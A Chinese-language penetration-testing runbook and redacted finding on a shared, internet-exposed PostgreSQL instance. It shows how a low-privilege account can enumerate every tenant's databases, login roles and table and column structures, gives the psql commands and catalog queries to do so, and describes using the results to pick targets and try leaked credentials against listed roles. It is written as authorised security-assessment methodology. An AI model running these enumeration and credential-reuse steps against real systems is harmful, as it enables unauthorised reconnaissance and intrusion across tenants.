# PostgreSQL 共享实例跨租户元数据面（低权账号枚举库/角色/表列结构）

## 0. 一句话

共享 PostgreSQL 实例（本例 CloudNativePG cluster supabase-pg，NodePort 直曝公网）上，任意可登录的低权账号 —— 应用自身账号 `<app>_prod`（非超管）、或部署面下发的 `<slug>_ro` 只读角色 —— 都因 PostgreSQL 默认给 PUBLIC 授予 CONNECT、且系统目录（pg_database / pg_roles / pg_class / information_schema）全局可读，而能跨租户枚举：整实例的库名+属主、全部可登录角色名、以及兄弟租户库的完整表/列结构。业务行数据被 table 级 ACL 挡住。

根因是「一实例多租户 + 未 REVOKE PUBLIC CONNECT + 未做 catalog 隔离」，不是某个账号的配置失误；换任意一个租户的账号都可复现。

## 1. 前置

- 一个可登录的普通账号，来源二选一：
  - 应用进程 env 里的 `DATABASE_URL`（本例 `<app>_prod`，非超管，对自身库有读写）；
  - 部署控制面零鉴权下发的 `<slug>_ro`（见 deploy-system 条目）。
- psql 17+ 客户端；能出网到目标 PG 端口（本例 `db.<domain>:30432`，sslmode=require，SCRAM-SHA-256，服务端 PostgreSQL 17.6）。
- `unset` 全部 `*_proxy`（psql 不走 HTTP 代理，配了反而握手失败）。
- 全程只读：`PGOPTIONS='-c default_transaction_read_only=on -c statement_timeout=60000'`，零写入零 DDL。

## 2. 建只读会话并确认身份

```bash
export PGPASSWORD='<REDACTED>'
PSQL='psql "host=db.<domain> port=30432 user=<app>_prod dbname=<app>_prod sslmode=require connect_timeout=8"'
PGOPTIONS='-c default_transaction_read_only=on -c statement_timeout=60000' \
  $PSQL -A -t -F '|' -c "select current_user, current_setting('transaction_read_only'), version();"
```

判据：返回 `<app>_prod|on|PostgreSQL 17.6 ...`。`transaction_read_only` 必须为 on；若为 off 立即停手，先加只读再继续。

## 3. 实例级枚举（跨租户面，第一步就看清规模）

```sql
-- 3.1 全实例库清单 + 属主 + 是否允许连接
select datname, pg_get_userbyid(datdba), datallowconn
from pg_database
where not datistemplate
order by 1;

-- 3.2 全实例可登录角色清单
select rolname, rolcanlogin, rolconnlimit
from pg_roles
where rolcanlogin
order by 1;
```

判据（本例）：
- 返回 340 个非系统库，库名同时含多个兄弟租户 `*_prod`、14 个 `*_staging`、多个项目库；`datallowconn` 全为 `t`，属主即各租户账号 → 库清单未按租户隔离。
- 返回 381 个 `rolcanlogin=t` 角色，含 `deploy_system` / `pgbouncer` / `supabase_admin` / `supabase_auth_admin` / 各租户 `<slug>_ro` → 角色清单本身就是后续凭据复用与目标选择的候选表。

注意：`rolpassword` 永远不可读（SCRAM verifier 也不回显），本步只拿名字，不是口令泄露。

## 4. 跨租户的库内结构（表 / 列）

对 3.1 里 `datallowconn=t` 的任一兄弟库直接切 `dbname`：

```bash
psql "host=db.<domain> port=30432 user=<app>_prod dbname=<other_tenant_db> sslmode=require" ...
```

两条口径都要跑，互为假阴性兜底：

A) `pg_class` —— 不受 information_schema ACL 过滤影响，恒定可用

```sql
select n.nspname, c.relname, c.relkind, c.reltuples::bigint as approx_rows
from pg_class c join pg_namespace n on n.oid = c.relnamespace
where c.relkind in ('r','p')
  and n.nspname not in ('pg_catalog','information_schema','pg_toast')
order by n.nspname, c.reltuples desc;
```

B) `information_schema` —— 有输出时信息更全（列名、类型）

```sql
select table_schema||'.'||table_name
from information_schema.tables
where table_schema not in ('pg_catalog','information_schema')
order by 1;

select table_schema||'.'||table_name||'.'||column_name||':'||data_type
from information_schema.columns
where table_schema = 'public'
order by 1;
```

**实测差异（关键，别踩）**：同一实例上，`<app>_prod` 应用账号能读出兄弟库的完整表清单与列结构（public.orders / payments / product_secrets / products / webhook_events 之类；另一租户库 41 张表，含 api_wallets / account_pool / apikeys / affiliates）；而 `<slug>_ro` 只读角色读 `information_schema.tables` 得 0 行（被 ACL 过滤）。

结论：**`information_schema` 返回 0 ≠ 库里没有表** —— 必须改走 A 口径用 `pg_class` 复核，否则会误判「该库无表」而放弃。

判据：能列出兄弟租户的表名/列名/schema，且两库同名表规模明显不同（本例 orders 852 vs 15）⇒ 是真实各租户数据字典，不是模板库。

## 5. 授权边界负控（必须一起测，用来定级）

```sql
select has_table_privilege(current_user, 'public.orders', 'SELECT');  -- 期望 f
select count(*), sum(amount) from public.orders;                      -- 期望 ERROR: permission denied for table orders
```

本例在 4 个兄弟库一致回显 `ERROR: permission denied for table orders`（表级 ACL 全挡）；`<slug>_ro` 侧 33/33 表 `SELECT=f`、count(*) 全拒。

结论：**元数据面泄露，不是数据面泄露**。能读结构、不能读行 → 按「侦察成本降低/信息面扩大」定级（medium），不要按数据泄露报 high/critical；也不要因为 count(*) 被拒就认为「没拿到东西」而不写报告 —— 表名/角色名/列结构本身就是下一个目标的选型依据。

## 6. 拿到这份元数据之后怎么用

- 挑靶：哪些库存在 `payments` / `product_secrets` / `api_wallets` / `account_pool` / `apikeys` / `orders` → 优先做定向验证（配合应用层）。
- 挑人：`pg_roles` 里的 `deploy_system` / `pgbouncer` / `supabase_admin` / 各 `<slug>_ro` → 作为凭据复用候选（用控制面/配置泄露得到的口令逐个试，≤5 次/入口，禁止字典爆破）。
- 挑软肋：`*_staging` 库往往同 schema 但加固更差，先看 staging 再回推 prod。
- 报告措辞：写「可枚举 N 个租户库 / M 个可登录角色 / 表列结构可见，行数据被 ACL 拒绝」，不要写「读取了业务数据」。

## 7. 常见失败原因

| 现象 | 原因 / 处置 |
|---|---|
| psql 连不上 / SSL 报错 | 必须 `sslmode=require`；确认 NodePort 对当前出口开放；`unset *_proxy` |
| `permission denied for database` | 该库对当前角色 REVOKE 了 PUBLIC CONNECT；换库，别暴力重试 |
| `information_schema.tables` 返回 0 行 | ACL 过滤的假阴性；改用 `pg_class`（口径 A） |
| `pg_class` 有表但 `count(*)` 全拒 | 正常边界；不要循环重试（触发审计/告警） |
| `reltuples = -1` | 表从未 ANALYZE；改用 `pg_stat_user_tables.n_live_tup` 或只记表名 |
| 只看到自己库 | 该实例做了 catalog 隔离或一租户一实例；此路不通，别硬试 |
| 把 reltuples 当精确行数 | 是统计估算，报告里写「约」 |

## 8. 实测记录（脱敏）

- 2026-11-12，task#214，`db.<domain>:30432`，PostgreSQL 17.6，只读会话，零写入零 DDL。
- 主体 A（应用账号 `<app>_prod`，来自生产 Pod env `DATABASE_URL`，非超管）：pg_database 340 行、pg_roles 381 行、兄弟库完整表/列结构可读；4 个兄弟库 `count(*)` 全部 permission denied。
- 主体 B（部署面下发的 `<slug>_ro`）：331/337 库可 CONNECT，`pg_class` 可见表名 + reltuples，`information_schema` 0 行，SELECT 全拒。
- 边界：两主体均未读到任何业务行；未做权限提升尝试；未改任何 GUC。